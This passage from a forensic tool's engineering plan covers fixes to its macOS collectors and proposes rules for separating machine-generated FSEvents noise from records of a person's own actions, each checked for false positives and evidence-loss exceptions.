disclosure honesty: the report will name the TRUE failure mode (open succeeded / open failed for a
different reason / genuinely encrypted content) instead of guessing "likely FileVault" at an `EBUSY`
that has nothing to do with encryption.

**Files:** `src/ForenSight.Modules/crossplatform/MacDeletedCollector.cs` (the `RawDevice` construction
in `ResolveTargetAsync`'s three return sites, or a single transform at the `FileStream` open call site
in `CollectAsync` — builder's choice of which is cleaner).

**Premise check, mandatory before writing this step's code:** *confirm `/dev/rdiskN` exists and is
openable on a real host (a `File.Exists`/open attempt), and record what specific error, if any, surfaces
once the CORRECT device path is used — success, a different `IOException` tied to genuine encrypted
content, or something else entirely. If `/dev/rdiskN` does not exist or does not behave as the
block/character convention predicts on this macOS version, do not build the swap blind — report what
was found instead.* The macOS/BSD block/character device split is a decades-old, stable kernel
convention and is not expected to vary by macOS version — but per the Real-Host Verification Gate's own
rule ("never trust an API/convention to hold on this host without checking it"), the gate stays even
though the underlying convention is well-documented elsewhere.

### 10.14 Build order

Ordered defects-before-filtering, as required, then lowest-risk-first within each class:

| Step | Target | Change | Where | Mechanism | Measured/projected win |
|---|---|---|---|---|---|
| 1 | FSEvents (§10.1) | Add DLS3 magic/trailer support to an already-fail-closed parser | `FsEventsParser.cs` | Defect fix | 0 → ≥1 record (exact count unmeasured; tripwire test mandatory) |
| 2 | APFS raw device (§10.13) | Open `/dev/rdiskN`, not `/dev/diskN`; correct the misattributed disclosure | `MacDeletedCollector.cs` | Defect fix | No fact-count claim; disclosure-honesty fix regardless of recovery outcome |
| 3 | Downloads Without Source URL / Quarantine (§10.6) | Drop the confirmed-dead `sender_name` field | `MacExecutionUsageCollector.cs` | Schema cleanup (corrected from a briefed "defect") | No row-count change; one column removed |
| 4 | Spotlight Store (§10.2) | Merge `store.db`/`.store.db` generations on `item_id` | `MacSpotlightCollector.cs` | Aggregate (§2c) | 100,874 → 50,437 |
| 5 | Spotlight Store (§10.3) | item_id/parent_id base-format cosmetic fix (parent-chain reconstruction stays declined) | `MacSpotlightCollector.cs` | Presentational | No count change |
| 6 | OS Install Log (§10.5) | Content ruleset before either cap; full-bounded read replacing the 5MB byte-tail; decode `timestamp_raw` | `MacInstallLogCollector.cs` (+ possible `common/` promotion of the read-and-cap idiom) | Hard-exclude (line-shape rules) + schema fix | 5,000 → 5,000 (content-quality fix, not volume) |
| 7 | Spotlight Store `other_properties` (§10.7) | Promote 4 keys, drop 25, leave `kMDItemContentTypeTree` open | `MacSpotlightCollector.cs` | Schema fix | 192.3 MB → 82.1 MB in this column (−57.3%) |
| 8 | Document Content (§10.8) | 13 new `"sub"`-scoped vendor-path rules | `noise-rules.json` | Classify-and-hide | Visible 12,705 → 8,292 |
| 9 | App Usage (§10.9) | Drop `stream`/`value`/one of `duration`/`duration_seconds` | wherever App Usage facts are built | Schema cleanup | No row-count change |
| — | Persistence Risk Indicator (§10.9) | Proposed, not built — analyzer-layer derived field | — | Deferred | — |

### 10.15 Projected totals

| | Total facts | Visible | Hidden |
|---|---:|---:|---:|
| Before (this baseline) | 162,067 | 155,209 | 6,858 |
| After steps 1–9 (D2 merge + N3 classify; D1's new FSEvents facts not counted, unmeasured) | 111,630 + (D1, unmeasured) | 100,359 + (D1) | 11,271 |

**The only true row-count reduction this round is D2's aggregation (−50,437) — everything else is a
schema fix, a disclosure fix, or a classify-and-hide reclassification (N3, +4,413 to hidden), matching
this document's own Linux round two precedent that not every round's job is volume reduction.** D1 adds
facts (a currently-broken collector starting to work), and its size is explicitly not estimated from a
three-file sample.

**The three riskiest proposals, ranked for a human to check first:**

1. **§10.13, the APFS raw-device swap.** The premise (block-vs-character device convention) is about
   as solid as a premise gets without a host trace, but the ultimate payoff — does a raw read of a
   FileVault-on volume's APFS structures actually recover anything — is completely unverified. Treat
   the disclosure fix as safe to ship independently of whether the recovery question ever resolves.
2. **§10.8, 13 new sub-scoped `noise-rules.json` entries in one pass.** Each was individually
   false-positive-checked against every user-content marker present in THIS baseline (zero hits), but
   the cumulative surface — a future vendor app placing genuine user data in a similarly-shaped
   container/support folder nobody has seeded yet — is the same standing risk category the Windows
   pass named for its own six-plus-rule batch (§7.8). All are classify, not exclude, which is the
   safety margin.
3. **§10.2, the Spotlight generation merge.** Assumes `item_id` is a stable key across both
   generations. On this host every id pairs cleanly (histogram uniformly `{2: 50437}`, zero
   collisions, confirmed both in the parsed output and by the on-disk file sizes/mtimes) — but an item
   that genuinely changed identity between generations (unmeasured, since this host shows none) is the
   theoretical gap a real-world seizure could expose that this baseline cannot.

Steps 1, 3, 4, 6, 7 and 9 are lower-risk than the three above, in that order: 1 only ADDS a capability
(cannot hide existing evidence, the same reasoning that ranked Linux's additive steps safest); 3, 6, 7
and 9 are schema/disclosure fixes verified against data already fully visible in this baseline, with no
filtering decision in any of them; 4's risk is named directly above rather than omitted for looking
like a clean win.

---

## 11. The user-interaction standard, applied per module

Planned by Fable 5, 2026-09-13, against `CLAUDE.md` §1a (new that day) and the operator's own
complaint: 141 cloud-sync rows sat under `Pictures/` in an earlier sweep, survived every path rule
because the path was genuinely user-owned, and were still noise — `cloudphotod` talking to its own
database, not a person opening a photo. §1a's test is narrower than "could a suspect have written
here" (§2a): **does this row record an act a PERSON performed?** This section is that test, made
operational, and applied against real data. No C# in this document; no collector touched.

**Data used, per the brief — not re-swept, not re-derived:**

- `/Users/priyanshu/Desktop/ForenSight-Reports/verify-20260913/2026-CF-9100/facts.json` — today's
  elevated real-host sweep, 52,470 facts, JSONL. Only two macOS sub-artifacts fired
  (`macOS FSEvents`, 44,368; `PII Hit`, 8,102) because this run used a narrower module set than Lab
  Mode. **This is the file every count in §11.2's FSEvents rules is measured against.**
- `/Users/priyanshu/Desktop/ForenSight-Reports/lab_testCase9/facts.json` — 2026-09-12 full Lab
  sweep, 276,900 facts, all macOS sub-artifacts present. **Used for §11.3's non-FSEvents artifacts**,
  and to cross-reference bundle ids (Persistence catalog) and domains (Browsing History) against
  other sub-artifacts in the same run.
- The stated round-three residual buckets (44,368 → 13,538, with the twelve named buckets and their
  counts) are cited as given, not re-derived. Read against `src/ForenSight.Modules/macos/
  FsEventsCollector.cs` as it stands on disk today (§11.0.1) — the code is considerably further
  along than `docs/PLAN-FIXES-2026-09-10.md`'s Item 1 text describes, which is what "round three
  landed only partially" turns out to mean in practice.

### 11.0.1 What "landed only partially" actually is, read from the code, not guessed

`FsEventsCollector.cs` already hard-excludes, at collection, past everything Item 1 (§10 above)
specified: `AddressBook`, `Knowledge`, `CrashReporter` (both locations), `Biome`, `FileProvider`,
plus a round-three-dated block (`CoreSpotlight`, `Assistant`, `DuetExpertCenter`,
`IntelligencePlatform`, `MediaAnalysis`, `AppleMediaServices`, `IdentityServices`, `Translation`,
`Trial`, `Catacomb`, `Daemon Containers`, `HomeKit`, `HTTPStorages`, `Photos`), an
`AppBundleInterior` regex, `OwnScratchPath`, `DeveloperToolchainState`, an `AtomicWriteTempFile`
regex (dot-prefixed reverse-DNS + 6-char suffix), a `NoSyncStagingFile` regex, `BrowserStorageFragments`,
and the `com.apple.*` bundle-container regex. The code's own comment states this exact host's
post-hard-exclude count: **44,368** — matching the file above byte-for-byte. So the 44,368-row file
already reflects everything above; what remains between 44,368 and the stated 13,538 is
`noise-rules.json`'s 20 `sub: "macOS FSEvents"` classify entries (browser-plumbing fragments and the
`mac-doc-*` vendor siblings) plus whatever the main session's own ongoing round is still finishing —
**neither of those is this section's job.** This section's job is the layer *on top*: rows that
survive ALL of the above, sit in a genuinely user-owned path, and are STILL not a person's act.

**One incidental defect noticed while reading the code, flagged and not chased further (not this
plan's job — CLAUDE.md: "never classify a parser defect as noise"):** `OwnScratchPath` is anchored
`^private/(?:tmp|var/folders/...)/forensight-`, which should catch
`private/tmp/forensight-browser-scratch-<hex>/...` (ForenSight's own scratch copies of a locked
browser SQLite file, made to read it without touching the live file). §11.2's own sampling still
found ~20 such rows in the 44,368-row file under that exact prefix. Either this file predates that
rule reaching this exact sub-case, or the regex has a gap on the `-browser-scratch-` variant — worth
a one-line look during the build, not investigated further here.

### 11.1 The reusable classification strategy — signals, ranked

CLAUDE.md §1a's test — *if the person had been asleep, would this row still exist?* — is the right
question but is not, by itself, something a module author can compute. Turned into signals a
collector can actually read off a record, ranked by how much they can be trusted:

| # | Signal | What it asks | Reliability | Why |
|---|---|---|---|---|
| 1 | **Writing-process identity** | Does the record itself name what wrote it (`_COMM`/`SYSLOG_IDENTIFIER`/`_PID` in journald; `exe=` in an auditd `SYSCALL`; a process name in an EDR/unified-log event)? Is that a daemon or a person's interactive shell/app? | **HIGH, when present** | Nothing is more direct than the OS's own attribution of the write. Already the backbone of the Linux journald/auditd pass (`_COMM` classification, §9.4). **Not available on every artifact** — see below. |
| 2 | **OS/vendor save-machinery naming convention** | Does the basename match a fixed, machine-only staging shape a save routine emits before the real write lands (SQLite `-wal`/`-shm`/`-journal`; `NSFileManager`'s dot-prefixed atomic-write temp; a sandbox extension's `.sb-<hex>-<random>` copy; Office's `~WRS{GUID}`/`~$` lock files; APFS's `.dat.nosync<hex>.<random>`)? | **HIGH** | The convention is enforced by the framework/kernel on every write of that kind, on every Mac, not authored by any one app or user. §2b's "prefer a native signal over a hand-built list" applies directly. **Caveat, stated once and inherited by every rule that uses this signal:** the shape is nominally something a hostile actor COULD imitate by naming their own file to match it. The mitigating fact, true for every rule in §11.2: these are all facts about a **secondary timeline artifact** (FSEvents records that *something* touched a path); the underlying file itself is independently seen and opened by File Listing / Document Content / carving, which do not consult this signal. Hiding a row here never hides the file. |
| 3 | **Sibling-artifact attribution** | Does another collector in the SAME run already parse this exact file properly and attribute its contents to a person (knowledgeC.db → App Usage; a LaunchAgent plist → Persistence catalog; a Wi-Fi plist → Saved Wi-Fi Networks)? | **HIGH, but narrow** | This is §2c's "one act, one row" applied ACROSS modules instead of within one. It only fires for a maintained, small cross-reference (a bundle id, a file path) against a real sibling fact from the SAME scan — never a fixed list of names, so it can't rot. It also can't be applied speculatively; if the sibling didn't run, or the file isn't in its scope, the rule must not fire (§11.3's Preferences rule is the worked example: only 57 of 210 rows have a bundle id present THIS scan's own Persistence catalog). |
| 4 | **Package/bundle-interior structure** | Is the path inside a `.app`, `.photoslibrary`, `.musiclibrary`, `.tvlibrary` etc. package's own internal database/cache tree, as opposed to the package's own top-level entry or the actual imported media it holds? | **MEDIUM-HIGH** | The `.xxx` bundle suffix is a real macOS UTI convention (already used for `AppBundleInterior`), but knowing WHICH subpath inside a given bundle type is "internal db" vs "the actual content" requires bundle-type-specific knowledge, so it can't be applied as one blanket regex across bundle types without checking each type's layout first (this is exactly why §10's Xcode-toolchain `content_type` filter stayed declined until a location signal existed). |
| 5 | **Burst/synchrony membership** (record_count, many rows sharing one timestamp or session id) | Is this one of many machine-paced, near-simultaneous writes? | **MEDIUM, corroborating only, never sole basis** | A daemon's periodic sync produces a burst; so does a person hammering save on one file, or a browser's OWN download-in-progress writes triggered by one click. Burst shape alone cannot tell "the daemon woke up on schedule" from "the person's click started a chain of automated writes." Use only alongside signal 1, 2 or 3. |
| 6 | **Filename entropy / human-chosen vs. machine-generated basename** | Does the name read as words a person typed ("10th marksheet.pdf") versus a hash/GUID/hex string ("ca00e95e707cd5bc_0")? | **LOW — never a sole basis** | This is the one signal a suspect fully controls in both directions: a hidden exfiltration script can be named "vacation_photos.jpg", and a legitimate cache blob is hash-named by design. The hard constraint in this task's brief applies directly here. Usable only as a weak corroborating hint alongside a structural signal (e.g., "no human-readable name AND inside a `.sb-` staging path"), never as the reason on its own. |

**The decision procedure for an artifact nobody has looked at yet:** check signal 1 first (does the
record carry its own writer identity — if yes, and the writer is a known daemon with no exec
tied to a user session, that alone is enough, matching the already-proven journald approach).
If absent, check signal 2 (is the row's own path/name a save-machinery byproduct the framework
writes on every save of that kind, regardless of who triggered it) — but always pair it with signal
4's context (is the SURVIVING base object — the thing the byproduct was staging — still separately
visible elsewhere in the same artifact or a sibling one; §11.2's exception check below is this
question, made concrete). If neither fires, check signal 3 (does a sibling module already own this
exact file, with a real fact from the same run to point at). Only once all three have been checked
and come up empty does a row default to VISIBLE — never to excluded on signal 5 or 6 alone.

### 11.2 macOS FSEvents — the primary target, rule by rule

FSEvents lacks signal 1 entirely: `FsEventsParser`'s record has no pid/process field — this is a
real, documented property of the on-disk format (the kernel event stream never carried a writer
identity; that is precisely why `record_count`/`event_flags_decoded`/`path` are the only fields the
Fact carries, confirmed by reading `FsEventsCollector.cs`'s own emitted fields above). Every rule
below therefore leans on signal 2 (a save-machinery naming convention) or signal 3 (a sibling
artifact), never signal 1, and that limitation is disclosed once here rather than re-argued at every
rule.

Every count below is measured directly against the 44,368-row `verify-20260913` file, via
`json.loads` over each line filtered to `SubArtifact == "macOS FSEvents"`, reading the `path` field.

#### Rule F1 — Sandbox atomic-write staging copies (`.sb-<8 hex>-<6 alnum>` suffix)

**Signal 2.** Whenever a sandboxed app is granted temporary read access to a security-scoped
resource (Keychain items are the textbook case), macOS's sandboxd stages a copy suffixed
`.sb-<8 hex chars>-<6 alphanumerics>` beside the original. **758 rows measured**, of which 635 are
`login.keychain-db.sb-...`, 99 `System.keychain.sb-...`, 24 `apsd.keychain.sb-...` — this alone is
99% (758/768) of the entire `Keychains` residual bucket named in the evidence.

**False-positive check:** zero matches under `Desktop/`, `Documents/`, `Downloads/`, `Pictures/`,
`Movies/`, `Music/` or `.ssh/` (checked directly against all 44,368 paths).

**Exception check:** every one of the 758 matched paths has its un-suffixed base file
(`login.keychain-db`, `System.keychain`, `apsd.keychain`) present as its OWN separate FSEvents row
in the same file — nothing named only by the staging copy. The 10 real keychain-file rows
(`login.keychain-db`, `System.keychain`, `system-keychain-2.db-shm`, `apsd.keychain`, the
per-keychain-database GUID folder's `keychain-2.db`/`user.kb` and their `-wal`/`.tmp` sidecars)
are untouched by this rule and stay fully visible — see the Keychains decline below for why they
must.

**Verdict: propose. High confidence.**

#### Rule F2 — WAL/SHM/journal/`.tmp` write-ahead sidecars (any path)

**Signal 2, named explicitly in CLAUDE.md §1a's own EXCLUDE list** ("WAL/SHM/journal sidecars — the
write, not the document"). **635 rows measured** (basename ends `-wal`, `-shm`, `-journal`, or
`.tmp`).

**False-positive check:** 24 of 635 fall under a path containing `Pictures/`, `Music/` or `Movies/`
— all 24 sampled individually, and all 24 are internal to a `.photoslibrary`/`.musiclibrary`/
`.tvlibrary` PACKAGE's own database/cache tree (`MediaAnalysis.sqlite-shm`,
`store.cloudphotodb-wal`, `Music Library.musiclibrary/.../Temp File.tmp`), never a person's actual
photo/song/video file — those live under the bundle's own content subpaths and carry their own,
separate, un-suffixed FSEvents rows untouched by this rule. Zero matches under `Desktop/`,
`Documents/`, `Downloads/`, `.ssh/`, or a bare (non-bundle) `Mobile Documents/`/`CloudDocs` path.
Checked separately against the four named browser-evidence basenames (`Cookies`, `History`,
`Bookmarks`, `Login Data`): 20 matches, but every one is `<name>.db-shm`/`.db-wal` (Safari's
`History.db-wal`, a `CallHistory.storedata-wal`, and ForenSight's OWN browser-parsing scratch
copies under `private/tmp/forensight-browser-scratch-*`) — the sidecar, never the named evidence
file itself, which keeps its own row.

**Exception check, and this is the one rule in this section where it actually bites:** of the 635
matched rows, **309 (49%) have NO separate row for their own un-suffixed base file** in this same
44,368-row set — the base file's own FSEvents record fell outside the retained log window. Every
one of the 309 was read by hand for what it names: `com.apple.RemoteManagementAgent/.../
RemoteManagement.sqlite`, `Library/HomeKit/core-cloudkit-shared.sqlite`, Microsoft
ApplicationInsights telemetry blobs, Claude Desktop's own `.plan-usage-history.json` staging,
`AppleMediaServices/.../cookies.sqlitedb`, and (checked separately) 11 that sit under a
`Pictures/`/`Music/`/`Movies/` path — all 11 are, again, a media-library PACKAGE's own internal
analysis/search database (`psi.sqlite`, `CLSLocationCache.sqlite`, `store.cloudphotodb`), never a
name a person chose. **None of the 309 names a user-created object; every one names a daemon's own
database.** The §1a exception protects a record that is "the only surviving evidence a USER OBJECT
existed" — a daemon's own internal db losing its "still active" signal is not that. Checked, not
assumed.

**Verdict: propose. High confidence, exception checked and cleared.**

#### Rule F3 — Bare Apple-bundle-id container directory entries

**Signal 4, extending an existing rule rather than inventing one.** `AppleBundleContainerPath`
already hard-excludes `Containers/com.apple.<x>/<content>` — but requires a trailing `/` after the
bundle id, so the container directory's OWN row (representing its creation, with no further path
segment: `Users/priyanshu/Library/Containers/com.apple.geod`) sails through untouched. **39 rows
measured** — every one a bare `com.apple.*` container directory entry with the identical daemon
list the existing rule already targets (`geod`, `Siri`, `routined`, `corerecents.recentsd`,
`mediaanalysisd`, `SiriNCService`, `accessibility.axassetsd`, `WorkflowKit.ShortcutsViewService`,
a run of `com.apple.siri.*`/`com.apple.aiml.*` extension ids).

**False-positive check:** zero matches under any user-content directory by construction — the
pattern only fires when the ENTIRE remaining path after `Containers/` is a `com.apple.` bundle id
with nothing further, which cannot describe a file inside Desktop/Documents/etc.

**Exception check:** the row this rule drops carries no information beyond "this container
directory exists" — the same fact is already recorded, permanently, by the container's own mkdir
in the filesystem and by every one of its (already correctly excluded) content rows. Nothing named
here is unique to this row.

**Verdict: propose as a one-line fix to the existing regex's anchor (`/` → `/` or end-of-string),
not a new mechanism. High confidence.**

#### Rule F4 — Microsoft Office AutoRecovery/lock temp files (`~WRS{GUID}`, `~$<name>`)

**Signal 2.** Word (and Office generally) stages an AutoRecovery/lock file next to the document
being edited, named `~WRS{<GUID>}` in its own `Application Support/Microsoft/Temp/` and `~$<name>`
as a lock file beside the real document. **84 rows measured**, entirely
`Library/Containers/com.microsoft.Word/Data/Library/Application Support/Microsoft/Temp/
~WRS{<GUID>}` — 100 of the 264-row `Library/Containers` residual bucket is `com.microsoft.Word`,
and these AutoRecovery temp names are 84 of those 100.

**False-positive check:** zero matches under `Desktop/`, `Documents/`, `Downloads/`, `Pictures/`,
`Movies/`, `Music/` or `.ssh/`.

**Exception check:** the real document being edited is a DIFFERENT file, at a DIFFERENT path
(wherever the person saved it — Desktop, Documents, iCloud Drive), and gets its own, separate,
untouched FSEvents row every time it is actually written. The `~WRS{GUID}` name never appears
anywhere else and never gets promoted to a real filename — it is deleted by Word itself when the
save completes cleanly. Nothing a person would recognise is lost.

**Verdict: propose. High confidence.**

#### Rule F5 — `private/var/log/CoreCapture/**` (Wi-Fi/driver diagnostic captures)

**Signal 2/kernel-noise hybrid — this one arguably belongs in §2a's hard-exclude list rather than
here, and is flagged as such.** `private/var/log/CoreCapture` holds `AppleBCMWLANCoreV3.0` and
similar driver subsystems' own automatic packet captures (`.pcapng`) and firmware/state logs,
timestamped and named entirely by the driver. **218 rows measured** (task evidence states 217 for
the fully-round-three'd file; the 1-row gap is explained by this file being pre-round-three-complete
and not investigated further).

**False-positive check:** zero matches outside `private/var/log/CoreCapture` by construction (root
device path, not reachable under any user directory).

**Exception check:** root-owned, kernel/driver-generated diagnostic output with no path segment a
person authored; nothing here could name a user object, since the entire tree is one driver
subsystem's own automatic capture directory.

**Verdict: propose, but recommend building this as a §2a HARD-EXCLUDE in `FsEventsCollector.cs`'s
existing `HardExcludedPathPrefixes` rather than a §1a classify rule — it satisfies both tests at
once ("could a suspect have put something here" is also NO: it's root-owned, driver-written, before
any process the suspect controls could touch it), and hard-exclude is cheaper and matches the
existing `private/var/db/`/`private/var/root/` siblings already in that exact array.**

#### Rule F6 — `.dropbox/logs/**` (Dropbox client's own debug log)

**Signal 2.** Dropbox's desktop client writes its own internal debug log under `~/.dropbox/logs/`,
with numbered, non-human filenames (`3/1-1e50-6aa48097`, `3/~1-1e50-6aa48097`). **108 rows
measured.** The actual synced files (`~/Dropbox/...`) are a completely separate tree, untouched.

**False-positive check:** zero matches under `Desktop/`, `Documents/`, `Downloads/`, `Pictures/`,
`Movies/`, `Music/`, `.ssh/`, or the real `~/Dropbox/` sync folder.

**Exception check:** this log's own content (which file synced when) is a POSSIBLE candidate for
the §1a exception — a Dropbox debug log line CAN be the only trace that a file the person put in
their Dropbox folder once existed and was later deleted before the scan. **This is a real caveat,
not fully clearable at the FSEvents layer**, because FSEvents only ever records that `.dropbox/
logs/3/1-1e50-...` itself was written — it does not (and cannot, from this artifact alone) tell
whether the log's OWN CONTENT names a since-deleted user file. Dropping the FSEvents row about the
debug log losing this timeline entry does not delete the debug log itself, which remains fully
present on disk for `crossplatform.contentextraction`/a future Dropbox-log-content parser to read
directly — this rule only removes ONE OF SEVERAL possible paths to that content, not the content.
**Stated plainly, per the brief's instruction: this exception cannot be fully checked from FSEvents
data alone; the mitigating fact is that nothing is destroyed, since the log file itself is
untouched and independently discoverable by any collector that reads file content.**

**Verdict: propose, with the caveat above disclosed in the same commit/footprint message, not
silently.**

#### Rule F7 — `Library/Logs/DiagnosticReports/**` and per-app internal `.log` files

**Signal 2/3.** Every `.ips`/`.diag`/`.core_analytics` file under any `DiagnosticReports/` directory
(root or per-container) is a macOS crash/diagnostic reporter's own automatic output — never
human-authored — **190 of the 227-row `Library/Logs` residual measured this way** (151 `.ips`, 36
`.diag`, 3 `.core_analytics`). The remaining 37 non-diagnostic `.log` files sampled by hand are all
app-internal debug logs (`Claude/*.log`, Adobe Creative Cloud `CoreSync*.log`, `Microsoft/
autoupdate.log`, Word's own `Diagnostics/WORD/*.log`) — same class, not separately ruled here
because 37 rows split across a dozen vendor names does not clear the "measured non-zero, worth a
distinct rule" bar the way the 190-row DiagnosticReports bucket does; left visible.

**False-positive check:** zero matches under `Desktop/`, `Documents/`, `Downloads/`, `Pictures/`,
`Movies/`, `Music/` or `.ssh/` (the tree only exists under `Library/Logs` and per-container `Data/
Library/Logs`).

**Exception check — this is CLAUDE.md's own named exception, applied directly, not just checked
against:** a crash report is not evidence of a PERSON's act, but it CAN be the only surviving trace
that a specific (possibly malicious) binary ran and crashed — CLAUDE.md's own EXCLUDE list names
"generic system crash dumps" for hard-exclude, but a crash report naming an unusual or unsigned
process is exactly the kind of record the exception protects. **This is why F7 is CLASSIFY, never
hard-exclude** (§2a's dividing question answered NO for "did a person write this" but the record
itself stays in `facts.json`/report for an analyst who wants it, consistent with how `Binary
Integrity`/execution artifacts are handled elsewhere in this codebase).

**Verdict: propose as classify-and-hide, not hard-exclude — the one rule in this section that is
deliberately NOT a full removal, precisely because of the exception.**

#### Rule F8 — `.docker/buildx/**` builder-instance state

**Signal 2.** Docker Buildx's own builder-context pointer file, atomically staged as
`.tmp-current<digits>` before being renamed to `current`. **102 rows measured**, entirely under
`~/.docker/buildx/`.

**False-positive check:** zero matches under `Desktop/`, `Documents/`, `Downloads/`, `Pictures/`,
`Movies/`, `Music/` or `.ssh/`.

**Exception check:** the file this rule touches records which builder is CURRENTLY active, not
anything a person named or authored — `current` (the resolved target of the atomic rename) keeps
its own separate row and stays visible; only the numbered `.tmp-current<digits>` staging copies are
excluded.

**Verdict: propose, low priority given the small count. Named as a tool-state pattern (any Mac
running Docker Desktop), not this specific machine's own quirk — unlike the `.claude`/`private/tmp`
decline below, Docker Buildx is common developer tooling that would appear on a real seized machine
too, so this is safe to generalise rather than declare operator-specific.**

#### Rule F9 — `Library/Preferences/*.plist` whose bundle id matches a LaunchAgent/Daemon THIS SCAN already catalogued

**Signal 3, the narrow, sibling-attribution answer to a bucket that otherwise must be declined —
see §11.4.** Cross-referencing all 210 `Library/Preferences/` FSEvents rows' bundle ids (stripping
`.plist`/`-lock`/`-new`/`.old`) against the `name` field of every fact this run's OWN `Persistence
(On-Disk Catalog)` sub-artifact already emitted (914 distinct LaunchAgent/LaunchDaemon ids in the
`lab_testCase9` sweep) yields **57 matches** — `com.apple.calaccessd`, `com.apple.sharingd`,
`com.apple.knowledge-agent`, `com.apple.tipsd`, `com.apple.metrickitd`, and 52 more, every one
independently confirmed by the OS's own `launchd` registration as a background service, not a
hand-built list.

**False-positive check:** by construction this can never match `Desktop/`, `Documents/`, etc. (the
whole bucket lives under `Library/Preferences`); more importantly it does NOT match
`com.apple.finder.plist`, `com.apple.Terminal.plist`, `com.apple.dock.plist`, `com.ableton.live.
plist`, `com.anthropic.claudefordesktop.plist`, `com.vmware.fusion.plist`, or any Safari settings
plist — none of those bundle ids appear in the Persistence catalog (they are ordinary foreground
apps, not separately `launchd`-registered agents), so they correctly stay visible.

**Exception check:** the underlying preference VALUE is never read by this rule (an FSEvents record
never carries plist content) — it only says "this file, whose owner is independently confirmed to
be a background service, was touched." A genuine settings change by a person inside one of these
57 files is a real possibility this rule cannot distinguish from the service's own periodic
self-write, and is knowingly given up — the alternative (leaving all 210 fully visible because 57
of them MIGHT reflect a person) is the declined option, stated in §11.4.

**Verdict: propose, narrow scope only (this cross-reference), explicitly NOT a broader `com.apple.*`
or path-based rule — see §11.4 for why the broader version is declined.**

### 11.2.1 Projected FSEvents reduction

| Rule | Rows removed (measured, `verify-20260913`, 44,368-row file) | Mechanism |
|---|---:|---|
| F1 — sandbox `.sb-` staging | 758 | classify/hard-exclude (extends `AtomicWriteTempFile`'s family) |
| F2 — WAL/SHM/journal/`.tmp` sidecars | 635 | hard-exclude |
| F3 — bare Apple container dir | 39 | hard-exclude (regex fix) |
| F4 — Office `~WRS`/`~$` temp | 84 | hard-exclude |
| F5 — CoreCapture driver captures | 218 | hard-exclude (recommend moving to §2a's array) |
| F6 — `.dropbox/logs` debug log | 108 | hard-exclude (caveat disclosed) |
| F7 — DiagnosticReports crash/diag | 190 | **classify-and-hide, not hard-exclude** |
| F8 — `.docker/buildx` state | 102 | hard-exclude |
| F9 — Preferences/LaunchAgent sibling match | 57 | classify-and-hide |
| **Union (no double-count)** | **2,191 of 44,368 (4.9%)** | |

**Stated honestly, not as a final number:** these 2,191 rows are additional to, not a replacement
for, round three's own remaining work (44,368 → 13,538 via `noise-rules.json`'s browser/vendor
classify rules, not built here). None of F1–F9's target buckets overlap the browser-plumbing or
`mac-doc-*` vendor fragments that round three's own rules key on, so they should be **additive** on
top of the eventual 13,538 — but this document cannot prove that without the actual post-round-three
file, which was not available to plan against (per the brief, no new sweep was run). **The build
step must re-measure F1–F9 against the real post-round-three sweep before claiming a combined
number** — this is the same survival-gate discipline as every other round in this file, not a new
rule invented for this section.

### 11.3 Other macOS sub-artifacts in `lab_testCase9` — per-artifact application

Each of these was checked individually against §11.1's procedure — not pattern-matched from the
FSEvents result. Where a rule is proposed, the count is measured against `lab_testCase9`
(276,900 facts, all macOS sub-artifacts present).

| Sub-artifact | Rows | What "direct user interaction" means here | Finding |
|---|---:|---|---|
| Search Terms | 4,240 | The literal string a person typed into a search box. | **Already clean.** Every row is, by construction, a person's typed input. No rule proposed. |
| Browsing History | 14,214 | A URL the person's browser recorded as a navigation (address bar, link click, bookmark, redirect target of one). | **Already clean at this layer.** (A finer signal — was this navigation a redirect the person never saw — is a browser-collector question, out of scope here.) |
| Privacy Grants (TCC) | 307 | A macOS privacy permission the person granted/denied at an OS prompt (`kTCCServiceMicrophone`, `kTCCServiceSystemPolicyDesktopFolder`, etc.), OR pushed by an MDM profile. | **Already clean; no rule.** `TCC.db` writes require either a user click on the system consent dialog or an enterprise profile — not ambient daemon churn, unlike most `Application Support` databases. |
| Recent Items (MRU) | 181 | An item a person opened via Finder's "Open Recent" / a save/open panel, decoded from an `LSSharedFileList` bookmark. | **Already clean; no rule.** One anomaly noted, not filtered: a `RecentServers` entry can point at a mount path (`/System/Volumes/Update/mnt1`) rather than a share the person actually opened — a §2/schema question for a future pass, not a §1a case (the ROW is still a real "recent item" list entry; the DECODED target is occasionally a system path). |
| App Usage | 6,032 | A `knowledgeC.db`-sessionized app-focus interval. | **Already handled by the collector's own `interaction` field** (`"brief"` vs `"sustained"`, e.g. a 1-second Finder focus flick vs. a 16-second VMware Fusion session) — this is exactly the signal §1a would ask for, already computed. No new collection rule; if the report doesn't yet let an analyst filter on `interaction`, that is a report/UI question, outside this collector-noise plan. |
| Persistence (On-Disk Catalog) | 929 | **Explicitly NOT a §1a case — reasoned, not pattern-matched.** A LaunchAgent plist (e.g. `com.dropbox.dropboxmacupdate.xpcservice`) is planted once, automatically, by an installer; if the person had been asleep for a year it would still be there. The "asleep test" would flag every row as noise. **That would be wrong.** §1a targets ephemeral ACTIVITY records; a persistence entry is durable CONFIGURATION state, and CLAUDE.md §1 names "user-level persistence" as its own HIGH-PRIORITY category precisely because the entry's mere existence (not the moment it was written) is the signal — it is one of the most common attacker/malware footholds. Applying §1a here would strip exactly the artifact class §1 protects. **No rule; the whole sub-artifact stays visible, on purpose.** |
| Process Snapshot | 1,084 | Not an activity log at all — a live enumeration of every process running AT SCAN TIME (`/sbin/launchd`, `logd`, `UserEventAgent`). | **§1a's frame does not apply to this artifact class — stated, not pattern-matched past.** A snapshot's value is "what is running now," independent of whether a person is at the keyboard; filtering it by "did a person start this" would remove the very daemons an investigator needs to see are running. Existing analyzer-layer signals (`is_path_verified`, `execution_sources`) are the right place for judgment here, not a §1a rule. No change proposed. |
| Cache (Metadata) | 1,938 | An HTTP resource cache entry — most are subresources (ads, CDNs, fonts, analytics beacons) loaded automatically while rendering a page the person DID visit, not a page they directly navigated to. | **Measured, then declined — the exception blocks it.** Cross-referencing cache `domain` against the SAME browser+profile's `Browsing History` netlocs: **1,658 of 1,938 (85.5%)** never appear as a directly-visited URL — a clean, well-supported candidate rule by signal 3. **Declined anyway**, because browser cache is a well-documented forensic technique for recovering evidence of a visit AFTER its History entry has rotated out or been deliberately cleared — dropping a cache row for a domain absent from History would, in exactly that scenario, delete the ONLY surviving record that the person's browser ever reached it. This is CLAUDE.md §1a's exception, and it is not a false alarm: browser History and Cache genuinely diverge under history-clearing, which is a realistic real-world scenario this artifact exists to survive. **No rule.** |
